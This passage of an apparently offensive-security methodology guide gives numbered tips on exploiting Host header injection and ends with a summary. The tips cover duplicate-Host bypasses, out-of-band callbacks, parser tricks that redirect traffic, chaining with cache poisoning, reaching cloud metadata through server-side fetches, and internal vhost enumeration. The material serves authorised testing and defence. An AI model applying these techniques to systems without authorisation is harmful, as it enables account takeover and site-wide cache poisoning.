3. Inspect all mail, not just reset: invitations, verification, "view in browser" and unsubscribe
   links all build from the request and are fixed later.
4. Duplicate Host is the usual bypass once a single forged name is blocked; curl cannot send it.
5. Use an OAST host as the name when the effect is blind, and attribute the callback by source IP, user
   agent and timing.
6. Port and userinfo shapes exploit parser differences: traffic goes to your host while the printed URL
   still shows the trusted name and port.
7. Chain with cache poisoning for blast radius: one request, every visitor, until the TTL ends. The
   procedure is in `cache-poisoning`; the trigger is here.
8. For SSR stacks, always test whether the name controls the server-side fetch base; that is where the
   class reaches cloud metadata.
9. A reflected name in a cached response is not a finding until a clean fetch reproduces it; check
   `X-Cache` and `Age` before claiming poisoning.
10. In Rails code, `_url` helpers used inside outbound HTTP calls turn this class into SSRF; grep for
    them together.
11. Internal subdomains that do not resolve publicly are the best vhost targets: enumerate them from
    certificate transparency and code search, then send them as Host to the public address.
12. Keep-alive state: send the canonical request first, the forged one second on the same connection;
    some proxies validate only the first.

## Summary

Host header injection is a trust bug about names: the request name becomes an absolute URL, a route, a
cache key or an access comparison. The procedure is baseline and sink classification, then the
precedence ladder, then wire-level and parsing variants, then the artifact that proves a consumer
acted. The money is in mailed links, cached shared keys, internal routing and host gates, and the proof
is the artifact, never the status code.
